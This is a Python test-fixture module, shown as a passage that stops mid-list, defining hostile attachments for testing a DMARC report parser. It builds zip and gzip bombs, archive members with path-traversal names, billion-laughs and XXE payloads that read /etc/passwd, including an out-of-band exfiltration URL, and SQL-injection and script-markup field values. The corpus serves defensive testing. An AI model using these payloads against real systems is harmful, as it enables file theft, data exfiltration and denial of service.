"""The hostile corpus: attachments and whole messages a safe ingester must survive.

Every :class:`HostileCase` is one attachment. ``expect`` is the set of acceptable
:class:`RejectCode` values (several where reasonable implementations differ).

* ``must_reject=True``: the parser must raise ``ReportRejected`` with a code in ``expect``.
* ``must_reject=False``: the input is harmless or sanitisable. Acceptable outcomes are
  *accepted* (optionally equal to ``report``, the ground truth the bytes encode) or *rejected*
  with a code in ``expect`` (any code when ``expect`` is empty). In every case nothing may be
  written to disk, memory must stay bounded, and ``forbidden_substrings`` (CR/LF, bidi
  overrides, ...) must not survive in any parsed text field, nor ``max_text_length`` be exceeded.

:meth:`HostileCase.check` and :meth:`HostileCase.check_report` turn these rules into messages.

Big streams (zip/gzip bombs) are assembled without allocating them; see :mod:`.zipbuild`.
"""

import base64
import dataclasses
import gzip
import random
import re
import struct
import zlib
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta

from dmarc_parser.config import Limits
from dmarc_parser.models import (
    AggregateReport,
    AlignResult,
    Disposition,
    DkimAuth,
    DkimResult,
    OverrideReason,
    PolicyPublished,
    Record,
    SpfAuth,
    SpfResult,
)
from dmarc_parser.parsing.errors import RejectCode

from . import mime
from .render import to_xml
from .zipbuild import (
    ZipEntry,
    build_zip,
    central_header,
    deflate_repeated,
    deflated_entry,
    eocd,
    gzip_member,
    local_header,
    raw_deflate,
)

__all__ = [
    "HostileCase",
    "HostileEmail",
    "hostile_attachments",
    "hostile_emails",
    "iter_text",
]

R = RejectCode
_BEGIN = datetime(2025, 1, 6, tzinfo=UTC)
_DAY = timedelta(days=1)
_BEGIN_TS = int(_BEGIN.timestamp())
_END_TS = _BEGIN_TS + 86399


def iter_text(obj: object) -> Iterator[str]:
    """Every string reachable inside a (nested) dataclass / tuple / enum-free value."""
    if isinstance(obj, str):
        yield obj
    elif isinstance(obj, tuple | list):
        for x in obj:
            yield from iter_text(x)
    elif dataclasses.is_dataclass(obj) and not isinstance(obj, type):
        for f in dataclasses.fields(obj):
            yield from iter_text(getattr(obj, f.name))


@dataclass(frozen=True, slots=True)
class HostileCase:
    name: str
    data: bytes
    filename: str
    content_type: str
    expect: frozenset[RejectCode]
    note: str
    must_reject: bool = True
    forbidden_substrings: tuple[str, ...] = ()
    max_text_length: int | None = None
    report: AggregateReport | None = None  # ground truth if the bytes are an acceptable report
    category: str = ""  # archive | bomb | xml | field | encoding | type

    def check(self, code: RejectCode | None) -> str | None:
        """Judge an outcome (``None`` = accepted); returns a problem description or ``None``."""
        if code is None:
            if self.must_reject:
                return (
                    f"{self.name}: accepted but must be rejected with one of {sorted(self.expect)}"
                )
            return None
        if self.expect and code not in self.expect:
            return f"{self.name}: rejected with {code} but expected one of {sorted(self.expect)}"
        return None

    def check_report(self, report: AggregateReport) -> list[str]:
        """Problems with a parsed report from an accepted case (forbidden text, over-long text)."""
        problems = []
        for text in iter_text(report):
            for bad in self.forbidden_substrings:
                if bad in text:
                    problems.append(f"{self.name}: {bad!r} survived in {text[:60]!r}")
            if self.max_text_length is not None and len(text) > self.max_text_length:
                problems.append(f"{self.name}: text of {len(text)} chars exceeds limit")
        if self.report is not None and report != self.report:
            problems.append(f"{self.name}: accepted but differs from ground truth")
        return problems


# --------------------------------------------------------------------------
# Building blocks
# --------------------------------------------------------------------------


def _base_report(n: int = 2, *, org_name: str = "google.com") -> AggregateReport:
    recs = tuple(
        Record(
            source_ip=f"198.51.100.{(i % 250) + 1}",
            count=10 + (i * 7) % 90,
            disposition=Disposition.NONE,
            dkim_aligned=AlignResult.PASS,
            spf_aligned=AlignResult.PASS,
            header_from="example.com",
            envelope_from="example.com",
            envelope_to="gmail.com",
            reasons=(OverrideReason("local_policy", "trusted"),) if i == 0 else (),
            dkim_auth=(DkimAuth("example.com", DkimResult.PASS, "sel1"),),
            spf_auth=(SpfAuth("example.com", SpfResult.PASS, "mfrom"),),
        )
        for i in range(n)
    )
    return AggregateReport(
        org_name=org_name,
        report_id="hostile-base-1",
        date_begin=_BEGIN,
        date_end=_BEGIN + _DAY - timedelta(seconds=1),
        policy=PolicyPublished("example.com", Disposition.QUARANTINE, Disposition.QUARANTINE, 100),
        records=recs,
        org_email="noreply-dmarc-support@google.com",
    )


_REPORT = _base_report()
_VALID_XML = to_xml(_REPORT, style="google", pretty=False)
_BIG_REPORT = _base_report(300)
_BIG_XML = to_xml(_BIG_REPORT, style="google", pretty=True)


def _sub(xml: bytes, tag: str, value: str | bytes, nth: int = 0) -> bytes:
    """Replace the text of the ``nth`` ``<tag>`` element (value is inserted verbatim)."""
    pat = re.compile(rb"(<" + tag.encode() + rb">)(.*?)(</" + tag.encode() + rb">)", re.S)
    matches = list(pat.finditer(xml))
    m = matches[nth]
    v = value if isinstance(value, bytes) else value.encode("utf-8")
    return xml[: m.start(2)] + v + xml[m.end(2) :]


def _with_doctype(xml: bytes, doctype: str) -> bytes:
    i = xml.index(b"?>") + 2
    return xml[:i] + b"\n" + doctype.encode() + b"\n" + xml[i:]


def _zip_of(name: str | bytes, content: bytes) -> bytes:
    return build_zip([deflated_entry(name, content)])


def _gz(content: bytes) -> bytes:
    return gzip.compress(content, mtime=0)


def _case(
    name: str,
    data: bytes,
    filename: str,
    ctype: str,
    expect: set[RejectCode] | frozenset[RejectCode],
    note: str,
    category: str,
    **kw: object,
) -> HostileCase:
    return HostileCase(
        name, data, filename, ctype, frozenset(expect), note, category=category, **kw
    )  # type: ignore[arg-type]


_ARCHIVE_CODES = {R.BAD_ARCHIVE}
_BOMB_CODES = {R.DECOMPRESSED_TOO_LARGE, R.COMPRESSION_RATIO}
_BOMB_PREFIX = b'<?xml version="1.0" encoding="UTF-8"?><feedback>'
_BOMB_SUFFIX = b"</feedback>"
_UNIT = b" " * (1 << 20)
_ZERO_UNIT = b"\x00" * (1 << 20)


def _bomb_total(limits: Limits) -> int:
    return min(max(1_100_000_000, 3 * limits.max_decompressed_bytes), 4_000_000_000)


def _repeats(total: int, prefix: bytes = b"", suffix: bytes = b"") -> int:
    return max(1, (total - len(prefix) - len(suffix)) // len(_UNIT))


# --------------------------------------------------------------------------
# Archive / compression cases
# --------------------------------------------------------------------------


def _archive_cases(limits: Limits) -> list[HostileCase]:
    out: list[HostileCase] = []
    add = out.append
    total = _bomb_total(limits)

    bomb = deflate_repeated(
        _BOMB_PREFIX, _UNIT, _repeats(total, _BOMB_PREFIX, _BOMB_SUFFIX), _BOMB_SUFFIX
    )
    add(
        _case(
            "zip_bomb_1gb",
            build_zip([ZipEntry(b"report.xml", bomb.data, bomb.crc, bomb.size)]),
            "report.zip",
            "application/zip",
            _BOMB_CODES,
            f"Honest zip: one deflate member that really expands to {bomb.size:,} bytes (~1000:1). "
            "Caps must trip while streaming, not from header sizes.",
            "bomb",
        )
    )

    lie = max(2 * limits.max_decompressed_bytes, 100_000_000)
    lie_d = deflate_repeated(
        _BOMB_PREFIX, _UNIT, _repeats(lie, _BOMB_PREFIX, _BOMB_SUFFIX), _BOMB_SUFFIX
    )
    add(
        _case(
            "zip_lying_header_sizes",
            build_zip(
                [
                    ZipEntry(
                        b"report.xml",
                        lie_d.data,
                        lie_d.crc,
                        lie_d.size,
                        usize_declared=len(_VALID_XML),
                    )
                ]
            ),
            "report.zip",
            "application/zip",
            _BOMB_CODES | _ARCHIVE_CODES | {R.XML_MALFORMED},
            f"Headers (local and central) declare {len(_VALID_XML)} uncompressed bytes; the stream "
            f"expands to {lie_d.size:,}. Declared sizes must never be trusted; zipfile truncates to "  # noqa: E501
            "the declared size and then fails the CRC (bad_archive is acceptable).",
            "bomb",
        )
    )

    add(
        _case(
            "gzip_bomb_1gb",
            gzip_member(bomb.data, bomb.crc, bomb.size),
            "report.xml.gz",
            "application/gzip",
            _BOMB_CODES,
            f"Single-member gzip expanding to {bomb.size:,} bytes of valid XML whitespace.",
            "bomb",
        )
    )

    zbomb = deflate_repeated(b"", _ZERO_UNIT, _repeats(total), b"")
    add(
        _case(
            "gzip_bomb_zeros",
            gzip_member(zbomb.data, zbomb.crc, zbomb.size),
            "report.xml.gz",
            "application/gzip",
            _BOMB_CODES | {R.XML_MALFORMED},
            "Single-member gzip of >1 GB of NUL bytes (not even XML): caps must fire before parsing.",  # noqa: E501
            "bomb",
        )
    )

    per = max(1, (limits.max_decompressed_bytes * 6 // 10) // len(_UNIT))
    n_members = 4
    members = []
    for i in range(n_members):
        pre = _BOMB_PREFIX if i == 0 else b""
        suf = _BOMB_SUFFIX if i == n_members - 1 else b""
        d = deflate_repeated(pre, _UNIT, per, suf)
        members.append(gzip_member(d.data, d.crc, d.size))
    add(
        _case(
            "gzip_multimember_bomb",
            b"".join(members),
            "report.xml.gz",
            "application/gzip",
            _BOMB_CODES | {R.XML_MALFORMED, R.BAD_ARCHIVE},
            f"{n_members} concatenated gzip members of ~{per} MiB each: every member is under the "
            "cap, the concatenation is over it. A decompressor that stops at the first member sees "
            "unterminated XML (xml_malformed).",
            "bomb",
        )
    )

    # Nesting ---------------------------------------------------------------
    nest = {R.NESTED_ARCHIVE, R.UNSUPPORTED_TYPE, R.XML_MALFORMED}
    inner_zip = _zip_of("inner.xml", _VALID_XML)
    inner_gz = _gz(_VALID_XML)
    add(
        _case(
            "zip_in_zip",
            _zip_of("inner.zip", inner_zip),
            "report.zip",
            "application/zip",
            nest,
            "A zip whose only member is a zip holding a valid report.",
            "archive",
        )
    )
    add(
        _case(
            "gzip_in_zip",
            _zip_of("inner.xml.gz", inner_gz),
            "report.zip",
            "application/zip",
            nest,
            "A zip whose only member is a gzip holding a valid report.",
            "archive",
        )
    )
    add(
        _case(
            "zip_in_gzip",
            _gz(inner_zip),
            "report.xml.gz",
            "application/gzip",
            nest,
            "A gzip holding a zip holding a valid report.",
            "archive",
        )
    )
    add(
        _case(
            "gzip_in_gzip",
            _gz(inner_gz),
            "report.xml.gz",
            "application/gzip",
            nest,
            "A gzip holding a gzip holding a valid report.",
            "archive",
        )
    )
    deep = inner_zip
    for _ in range(20):
        deep = _zip_of("next.zip", deep)
    add(
        _case(
            "zip_nested_depth_20",
            deep,
            "report.zip",
            "application/zip",
            nest,
            "20 zips deep (an unbounded recursive unzip walks all of them).",
            "archive",
        )
    )

    # Member structure ------------------------------------------------------
    add(
        _case(
            "zip_two_members",
            build_zip([deflated_entry("a.xml", _VALID_XML), deflated_entry("b.xml", _VALID_XML)]),
            "reports.zip",
            "application/zip",
            {R.ARCHIVE_MEMBERS},
            "Two valid reports in one zip; exactly one member is allowed.",
            "archive",
        )
    )
    add(
        _case(
            "zip_empty",
            b"PK\x05\x06" + b"\x00" * 18,
            "report.zip",
            "application/zip",
            {R.BAD_ARCHIVE, R.ARCHIVE_MEMBERS},
            "A zip with no entries (just the EOCD record).",
            "archive",
        )
    )
    add(
        _case(
            "zip_directory_only",
            build_zip([ZipEntry(b"reports/", b"", 0, 0, method=0, external_attr=0x10)]),
            "report.zip",
            "application/zip",
            {R.ARCHIVE_MEMBERS, R.BAD_ARCHIVE},
            "A zip holding only a directory entry.",
            "archive",
        )
    )
    add(
        _case(
            "zip_directory_plus_file",
            build_zip(
                [
                    ZipEntry(b"reports/", b"", 0, 0, method=0, external_attr=0x10),
                    deflated_entry("reports/r.xml", _VALID_XML),
                ]
            ),
            "report.zip",
            "application/zip",
            {R.ARCHIVE_MEMBERS},
            "A directory entry plus one file holding a valid report: a parser that counts only files "  # noqa: E501
            "may accept it (then it must equal the ground truth).",
            "archive",
            must_reject=False,
            report=_REPORT,
        )
    )
    rng = random.Random(99)
    add(
        _case(
            "zip_encrypted",
            build_zip(
                [ZipEntry(b"report.xml", rng.randbytes(120), 0x12345678, 500, 8, flags=0x0001)]
            ),
            "report.zip",
            "application/zip",
            {R.ENCRYPTED_ARCHIVE, R.BAD_ARCHIVE},
            "General-purpose flag bit 0 (traditional encryption) set on the only member.",
            "archive",
        )
    )
    add(
        _case(
            "zip_encrypted_aes",
            build_zip(
                [
                    ZipEntry(
                        b"report.xml",
                        rng.randbytes(120),
                        0,
                        500,
                        99,
                        flags=0x0001,
                        extra=struct.pack("<HHHHBH", 0x9901, 7, 2, 0x4541, 3, 8),
                    )
                ]
            ),
            "report.zip",
            "application/zip",
            {R.ENCRYPTED_ARCHIVE, R.BAD_ARCHIVE},
            "WinZip AES entry (method 99, encryption flag).",
            "archive",
        )
    )
    add(
        _case(
            "zip_unsupported_method",
            build_zip([ZipEntry(b"report.xml", rng.randbytes(80), 0, 500, 9)]),
            "report.zip",
            "application/zip",
            {R.BAD_ARCHIVE, R.UNSUPPORTED_TYPE},
            "Compression method 9 (deflate64) over garbage.",
            "archive",
        )
    )

    for label, member in (
        ("dotdot", "../../etc/passwd"),
        ("absolute", "/etc/cron.d/evil"),
        ("backslash", "..\\..\\windows\\system32\\evil.xml"),
        ("drive", "C:\\evil.xml"),
        ("dotdot_xml", "../../../../tmp/mockgen-pwned.xml"),
    ):
        add(
            _case(
                f"zip_member_traversal_{label}",
                _zip_of(member, _VALID_XML),
                "report.zip",
                "application/zip",
                set(),
                f"Valid report whose only member is named {member!r}. Member names must be ignored: "  # noqa: E501
                "accept (equal to ground truth) or reject, but never create a file at that path.",
                "archive",
                must_reject=False,
                report=_REPORT,
            )
        )

    # 100k central directory entries sharing one local header (~5 MB).
    name = b"x00000"
    lh = local_header(name, method=0, flags=0, crc=0, csize=0, usize=0)
    cd = b"".join(
        central_header(
            b"x%05d" % (i % 100000), method=0, flags=0, crc=0, csize=0, usize=0, offset=0
        )
        for i in range(100_000)
    )
    add(
        _case(
            "zip_100k_entries",
            lh + cd + eocd(100_000, len(cd), len(lh)),
            "report.zip",
            "application/zip",
            {R.ARCHIVE_MEMBERS, R.BAD_ARCHIVE},
            "ZIP64 central directory with 100,000 entries that all point at one empty local header.",  # noqa: E501
            "archive",
        )
    )

    # Corruption ------------------------------------------------------------
    good_zip = _zip_of("report.xml", _BIG_XML)
    add(
        _case(
            "zip_truncated",
            good_zip[: len(good_zip) * 6 // 10],
            "report.zip",
            "application/zip",
            {R.BAD_ARCHIVE},
            "A valid zip cut off at 60% (no end-of-central-directory).",
            "archive",
        )
    )
    good_gz = _gz(_BIG_XML)
    add(
        _case(
            "gzip_truncated",
            good_gz[: len(good_gz) * 7 // 10],
            "report.xml.gz",
            "application/gzip",
            {R.BAD_ARCHIVE, R.XML_MALFORMED},
            "A valid gzip cut off at 70% (no trailer).",
            "archive",
        )
    )
    crc = zlib.crc32(_BIG_XML) ^ 0xDEADBEEF
    add(
        _case(
            "zip_bad_crc",
            build_zip([ZipEntry(b"report.xml", raw_deflate(_BIG_XML), crc, len(_BIG_XML))]),
            "report.zip",
            "application/zip",
            {R.BAD_ARCHIVE},
            "A zip whose recorded CRC-32 does not match the data.",
            "archive",
        )
    )
    add(
        _case(
            "gzip_bad_crc",
            gzip_member(raw_deflate(_BIG_XML), crc, len(_BIG_XML)),
            "report.xml.gz",
            "application/gzip",
            {R.BAD_ARCHIVE},
            "A gzip whose trailer CRC-32 does not match the data.",
            "archive",
        )
    )
    add(
        _case(
            "gzip_trailing_garbage",
            good_gz + b"\x00" * 3 + b"garbage" * 20,
            "report.xml.gz",
            "application/gzip",
            {R.BAD_ARCHIVE},
            "A valid gzip member followed by junk that is not a gzip header.",
            "archive",
            must_reject=False,
            report=_BIG_REPORT,
        )
    )
    return out


# --------------------------------------------------------------------------
# XML-level attacks
# --------------------------------------------------------------------------


def _xml_cases(limits: Limits) -> list[HostileCase]:
    out: list[HostileCase] = []
    add = out.append
    x = "report.xml"
    xt = "text/xml"

    ents = ['<!ENTITY lol "lol">']
    for i in range(1, 10):
        prev = f"&lol{i - 1 if i > 1 else ''};"
        ents.append(f'<!ENTITY lol{i} "{prev * 10}">')
    dt = "<!DOCTYPE lolz [\n" + "\n".join(ents) + "\n]>"
    add(
        _case(
            "xml_billion_laughs",
            _sub(_with_doctype(_VALID_XML, dt), "org_name", "&lol9;"),
            x,
            xt,
            {R.XML_FORBIDDEN},
            "Classic nested-entity expansion (lol9, ~3 GB if expanded).",
            "xml",
        )
    )

    big_ent = "a" * 50_000
    qdoc = _with_doctype(_VALID_XML, f'<!DOCTYPE q [<!ENTITY a "{big_ent}">]>')
    add(
        _case(
            "xml_quadratic_blowup",
            _sub(qdoc, "org_name", "&a;" * 50_000),
            x,
            xt,
            {R.XML_FORBIDDEN},
            "A 50 kB entity referenced 50,000 times (2.5 GB if expanded) with no nesting.",
            "xml",
        )
    )

    add(
        _case(
            "xml_xxe_file",
            _sub(
                _with_doctype(
                    _VALID_XML, '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                ),
                "org_name",
                "&xxe;",
            ),
            x,
            xt,
            {R.XML_FORBIDDEN},
            "External entity reading /etc/passwd into org_name.",
            "xml",
            forbidden_substrings=("root:", "/bin/"),
        )
    )
    add(
        _case(
            "xml_external_dtd",
            _with_doctype(_VALID_XML, '<!DOCTYPE feedback SYSTEM "http://127.0.0.1:9/evil.dtd">'),
            x,
            xt,
            {R.XML_FORBIDDEN, R.XML_MALFORMED},
            "DOCTYPE pointing at an external DTD (loopback; a vulnerable parser would fetch it).",
            "xml",
        )
    )
    add(
        _case(
            "xml_parameter_entities",
            _with_doctype(
                _VALID_XML,
                '<!DOCTYPE x [<!ENTITY % file SYSTEM "file:///etc/passwd">'
                "<!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM 'http://127.0.0.1:9/?x=%file;'>\">"
                "%eval;%exfil;]>",
            ),
            x,
            xt,
            {R.XML_FORBIDDEN, R.XML_MALFORMED},
            "Parameter-entity out-of-band exfiltration of /etc/passwd.",
            "xml",
            forbidden_substrings=("root:",),
        )
    )
    add(
        _case(
            "xml_dtd_internal_empty",
            _with_doctype(_VALID_XML, "<!DOCTYPE feedback [ ]>"),
            x,
            xt,
            {R.XML_FORBIDDEN},
            "An empty internal DTD subset: harmless, but the plan forbids DTDs outright.",
            "xml",
            must_reject=False,
            report=_REPORT,
        )
    )
    xi = _VALID_XML.replace(
        b"<extra_contact_info>",
        b'<extra_contact_info><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" '
        b'href="file:///etc/passwd" parse="text"/>',
    )
    add(
        _case(
            "xml_xinclude",
            xi,
            x,
            xt,
            {R.XML_FORBIDDEN},
            "XInclude of /etc/passwd inside an ignored element. Harmless if XInclude is not "
            "processed (the stdlib/defusedxml parsers ignore it); it must never be expanded.",
            "xml",
            must_reject=False,
            forbidden_substrings=("root:",),
            report=_REPORT,
        )
    )

    depth = 100_000
    add(
        _case(
            "xml_deep_nesting_100k",
            b"<feedback>" + b"<a>" * depth + b"</a>" * depth + b"</feedback>",
            x,
            xt,
            {R.XML_LIMITS, R.XML_MALFORMED},
            f"{depth:,} levels of nested elements.",
            "xml",
        )
    )

    n_flood = int(limits.max_xml_elements * 1.5)
    flood = b"<feedback>" + b"<r/>" * n_flood + b"</feedback>"
    add(
        _case(
            "xml_element_flood",
            _gz(flood),
            "report.xml.gz",
            "application/gzip",
            {R.XML_LIMITS, R.COMPRESSION_RATIO},
            f"{n_flood:,} sibling elements (1.5x max_xml_elements), gzip-compressed to a few kB.",
            "xml",
        )
    )

    n_rec = limits.max_records + 1
    rec = (
        "<record><row><source_ip>{ip}</source_ip><count>1</count><policy_evaluated>"
        "<disposition>none</disposition><dkim>pass</dkim><spf>pass</spf></policy_evaluated></row>"
        "<identifiers><header_from>example.com</header_from></identifiers>"
        "<auth_results></auth_results></record>"
    )
    head = _VALID_XML[: _VALID_XML.index(b"<record>")]
    body = "".join(
        rec.format(ip=f"{11 + (i >> 16)}.{(i >> 8) & 255}.{i & 255}.1") for i in range(n_rec)
    )
    add(
        _case(
            "xml_too_many_records",
            _gz(head + body.encode() + b"</feedback>"),
            "report.xml.gz",
            "application/gzip",
            {R.TOO_MANY_RECORDS, R.XML_LIMITS},
            f"A structurally valid report with {n_rec:,} records (max_records + 1).",
            "xml",
        )
    )

    pad = b" " * (limits.max_attachment_bytes + 1024 - len(_BOMB_PREFIX) - len(_BOMB_SUFFIX))
    add(
        _case(
            "oversized_attachment",
            _BOMB_PREFIX + pad + _BOMB_SUFFIX,
            x,
            xt,
            {R.TOO_LARGE},
            f"A {limits.max_attachment_bytes + 1024:,}-byte XML document (max_attachment_bytes + 1 kB).",  # noqa: E501
            "xml",
        )
    )

    add(
        _case(
            "xml_truncated",
            _VALID_XML[: len(_VALID_XML) * 3 // 4],
            x,
            xt,
            {R.XML_MALFORMED},
            "A valid report cut off mid-document.",
            "xml",
        )
    )
    add(
        _case(
            "xml_multiple_roots",
            _VALID_XML + b"<feedback/>",
            x,
            xt,
            {R.XML_MALFORMED},
            "Two root elements.",
            "xml",
        )
    )
    add(
        _case(
            "xml_trailing_garbage",
            _VALID_XML + b"\x00\x00garbage",
            x,
            xt,
            {R.XML_MALFORMED},
            "Junk after the root element.",
            "xml",
        )
    )

    # Not a report ----------------------------------------------------------
    add(
        _case(
            "html_named_xml",
            b"<!DOCTYPE html><html><head><title>x</title></head><body><p>hi<br>there</body></html>",
            x,
            xt,
            {R.XML_FORBIDDEN, R.XML_MALFORMED, R.UNSUPPORTED_TYPE, R.NOT_DMARC},
            "An HTML page (unclosed tags, DOCTYPE) named report.xml.",
            "type",
        )
    )
    add(
        _case(
            "xml_wrong_root",
            b'<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml">'
            b"<body><p>not a report</p></body></html>",
            x,
            xt,
            {R.NOT_DMARC},
            "Well-formed XML (XHTML) that is not an aggregate report.",
            "xml",
        )
    )
    add(
        _case(
            "xml_rss_feed",
            b'<?xml version="1.0"?><rss version="2.0"><channel><title>t</title></channel></rss>',
            x,
            xt,
            {R.NOT_DMARC},
            "A well-formed RSS feed.",
            "xml",
        )
    )
    meta_only = _VALID_XML[: _VALID_XML.index(b"<policy_published>")] + b"</feedback>"
    add(
        _case(
            "xml_missing_policy_and_records",
            meta_only,
            x,
            xt,
            {R.NOT_DMARC, R.INVALID_FIELD},
            "A <feedback> with report_metadata only.",
            "xml",
        )
    )
    rng = random.Random(7)
    add(
        _case(
            "garbage_binary",
            b"\x00" + rng.randbytes(4096),
            "report.xml.gz",
            "application/gzip",
            {R.UNSUPPORTED_TYPE, R.XML_MALFORMED, R.BAD_ARCHIVE},
            "4 kB of random bytes claiming to be gzip.",
            "type",
        )
    )
    add(
        _case(
            "empty_file",
            b"",
            x,
            xt,
            {R.UNSUPPORTED_TYPE, R.XML_MALFORMED, R.BAD_ARCHIVE},
            "A zero-length attachment.",
            "type",
        )
    )
    add(
        _case(
            "pe_executable_named_zip",
            b"MZ\x90\x00\x03\x00\x00\x00" + rng.randbytes(2000),
            "report.zip",
            "application/zip",
            {R.UNSUPPORTED_TYPE, R.BAD_ARCHIVE},
            "A Windows executable named .zip.",
            "type",
        )
    )
    png = b"\x89PNG\r\n\x1a\n" + rng.randbytes(500)
    add(
        _case(
            "png_named_xml",
            png,
            x,
            "application/xml",
            {R.UNSUPPORTED_TYPE, R.XML_MALFORMED},
            "An image named .xml.",
            "type",
        )
    )
    add(
        _case(
            "valid_xml_wrong_mime",
            _VALID_XML,
            "report.pdf",
            "application/pdf",
            {R.UNSUPPORTED_TYPE},
            "A valid report labelled application/pdf, named .pdf: content sniffing may accept it.",
            "type",
            must_reject=False,
            report=_REPORT,
        )
    )
    add(
        _case(
            "gzip_named_zip",
            _gz(_VALID_XML),
            "report.zip",
            "application/zip",
            set(),
            "A valid gzip report that claims to be a zip: sniffing should accept it.",
            "type",
            must_reject=False,
            report=_REPORT,
        )
    )
    return out


# --------------------------------------------------------------------------
# Encodings
# --------------------------------------------------------------------------


def _encoding_cases() -> list[HostileCase]:
    out: list[HostileCase] = []
    add = out.append
    bad = {R.XML_MALFORMED, R.UNSUPPORTED_TYPE}
    text = _VALID_XML.decode()
    add(
        _case(
            "encoding_utf8_bom",
            b"\xef\xbb\xbf" + _VALID_XML,
            "report.xml",
            "text/xml",
            bad,
            "Valid UTF-8 with a byte-order mark.",
            "encoding",
            must_reject=False,
            report=_REPORT,
        )
    )
    u16 = text.replace("UTF-8", "UTF-16")
    add(
        _case(
            "encoding_utf16_le_bom",
            b"\xff\xfe" + u16.encode("utf-16-le"),
            "report.xml",
            "text/xml",
            bad,
            "UTF-16LE with BOM and a matching declaration (valid XML).",
            "encoding",
            must_reject=False,
            report=_REPORT,
        )
    )
    add(
        _case(
            "encoding_utf16_be_bom",
            b"\xfe\xff" + u16.encode("utf-16-be"),
            "report.xml",
            "text/xml",
            bad,
            "UTF-16BE with BOM and a matching declaration (valid XML).",
            "encoding",
            must_reject=False,
            report=_REPORT,
        )
    )
    rep = dataclasses.replace(_REPORT, org_name="Müller Mail Ünïted")
    lat = to_xml(rep, style="google", pretty=False).decode().replace("UTF-8", "ISO-8859-1")
    add(
        _case(
            "encoding_latin1_declared",
            lat.encode("latin-1"),
            "report.xml",
            "text/xml",
            bad,
            "ISO-8859-1 declared and used, with non-ASCII in org_name.",
            "encoding",
            must_reject=False,
            report=rep,
        )
    )
    add(
        _case(
            "encoding_lying_declaration",
            _sub(_VALID_XML, "org_name", b"caf\xe9 \xff\xfe broken"),
            "report.xml",
            "text/xml",
            {R.XML_MALFORMED},
            "Declares UTF-8 but contains invalid UTF-8 byte sequences.",
            "encoding",
        )
    )
    add(
        _case(
            "encoding_unknown_declaration",
            _VALID_XML.replace(b"UTF-8", b"x-bogus-9"),
            "report.xml",
            "text/xml",
            {R.XML_MALFORMED},
            "Declares an encoding that does not exist (the stdlib raises LookupError, not ParseError: must be mapped to xml_malformed, not crash).",  # noqa: E501
            "encoding",
        )
    )
    return out


# --------------------------------------------------------------------------
# Field-level attacks
# --------------------------------------------------------------------------


@dataclass(frozen=True, slots=True)
class _Field:
    name: str
    tag: str
    value: str | bytes
    note: str
    must_reject: bool = True
    expect: tuple[RejectCode, ...] = (R.INVALID_FIELD,)
    nth: int = 0
    forbidden: tuple[str, ...] = ()
    max_len: int | None = None


_BIDI = "\u202a\u202b\u202c\u202d\u202e\u2066\u2067\u2068\u2069"
_CTRL = ("\r", "\n", "\x7f", "\x85", "\u2028", "\u2029")

_FIELDS: tuple[_Field, ...] = (
    # source_ip
    _Field("ip_octet_overflow", "source_ip", "999.1.1.1", "IPv4 octet out of range."),
    _Field("ip_too_short", "source_ip", "1.2.3", "Three-part address."),
    _Field("ip_not_an_ip", "source_ip", "not-an-ip", "Hostname instead of an IP."),
    _Field("ip_bad_ipv6", "source_ip", "2001:db8::g", "Invalid hex digit in IPv6."),
    _Field("ip_cidr", "source_ip", "192.0.2.0/24", "A network, not an address."),
    _Field("ip_with_sql", "source_ip", "1.2.3.4'; DROP TABLE reports;--", "SQL after an address."),
    _Field(
        "ip_leading_zeros", "source_ip", "010.001.001.001", "Zero-padded octets (ambiguous octal)."
    ),
    _Field("ip_empty", "source_ip", "", "Empty source_ip."),
    _Field(
        "ip_ipv6_scope_id",
        "source_ip",
        "fe80::1%eth0",
        "Link-local with scope id: not a canonical address; "
        "accept only if normalised, else reject.",
        must_reject=False,
        forbidden=("%",),
    ),
    # count
    _Field("count_negative", "count", "-5", "Negative message count."),
    _Field(
        "count_zero", "count", "0", "Zero count (meaningless; reject or keep).", must_reject=False
    ),
    _Field("count_huge", "count", "99999999999999999999", "Count beyond 64-bit integers."),
    _Field("count_nonnumeric", "count", "abc", "Non-numeric count."),
    _Field("count_float", "count", "1.5", "Fractional count."),
    _Field("count_exponent", "count", "1e9", "Exponent notation."),
    _Field("count_empty", "count", "", "Empty count."),
    # dates
    _Field("date_begin_after_end", "begin", str(_END_TS + 86400), "begin later than end."),
    _Field("date_year_1970", "begin", "0", "begin at the epoch."),
    _Field("date_far_future", "begin", "4102444800", "begin in the year 2100."),
    _Field("date_overflow", "begin", "99999999999999999999", "Timestamp beyond datetime's range."),
    _Field("date_nonnumeric", "begin", "yesterday", "Non-numeric begin."),
    _Field("date_negative", "begin", "-1", "Negative timestamp."),
    _Field(
        "date_end_nonnumeric",
        "end",
        "2025-01-06T23:59:59Z",
        "ISO string where an epoch is required.",
    ),
    # enums
    _Field("disposition_unknown", "disposition", "burn", "Unknown disposition."),
    _Field("policy_p_unknown", "p", "explode", "Unknown published policy."),
    _Field("pct_nonnumeric", "pct", "abc", "Non-numeric pct."),
    _Field("pct_out_of_range", "pct", "150", "pct above 100 (clamp or reject).", must_reject=False),
    _Field("adkim_unknown", "adkim", "x", "Unknown alignment mode.", must_reject=False),
    # domains
    _Field("domain_spaces", "domain", "exa mple.com", "Spaces in the policy domain."),
    _Field("domain_slashes", "domain", "example.com/../../etc/passwd", "Path-like policy domain."),
    _Field(
        "domain_script",
        "domain",
        "&lt;script&gt;alert(1)&lt;/script&gt;.com",
        "Markup in the policy domain.",
    ),
    _Field("domain_empty", "domain", "", "Empty policy domain."),
    _Field("domain_label_too_long", "domain", "a" * 70 + ".com", "A 70-character DNS label."),
    _Field(
        "domain_too_long",
        "domain",
        ".".join(["abcdefghij"] * 30) + ".com",
        "A 300-character domain.",
    ),
    _Field("header_from_spaces", "header_from", "exa mple.com", "Spaces in header_from."),
    _Field("header_from_slashes", "header_from", "example.com/../x", "Path-like header_from."),
    _Field(
        "header_from_script",
        "header_from",
        "&lt;script&gt;alert(1)&lt;/script&gt;",
        "Markup in header_from.",
    ),
    _Field(
        "envelope_from_script",
        "envelope_from",
        "&lt;img src=x onerror=alert(1)&gt;",
        "Markup in envelope_from.",
        must_reject=False,
        forbidden=("<", ">"),
    ),
    # free text
    _Field(
        "sqli_org_name",
        "org_name",
        "Robert'); DROP TABLE reports;--",
        "SQL injection in org_name.",
        must_reject=False,
        expect=(),
    ),
    _Field(
        "sqli_report_id",
        "report_id",
        "1' OR '1'='1' --",
        "SQL injection in report_id.",
